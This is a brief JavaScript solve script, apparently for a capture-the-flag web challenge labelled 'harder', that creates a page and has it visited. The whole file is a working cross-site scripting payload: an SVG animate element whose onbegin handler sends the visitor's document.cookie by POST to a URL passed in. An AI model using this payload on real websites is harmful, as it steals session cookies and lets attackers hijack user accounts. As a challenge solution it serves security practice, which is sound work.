import { createAndVisit } from './solve-common.js';
await createAndVisit('harder', (url) => `<svg><animate onbegin="fetch(${JSON.stringify(url)},{method:'POST',mode:'no-cors',body:document.cookie})" attributeName=x>`);
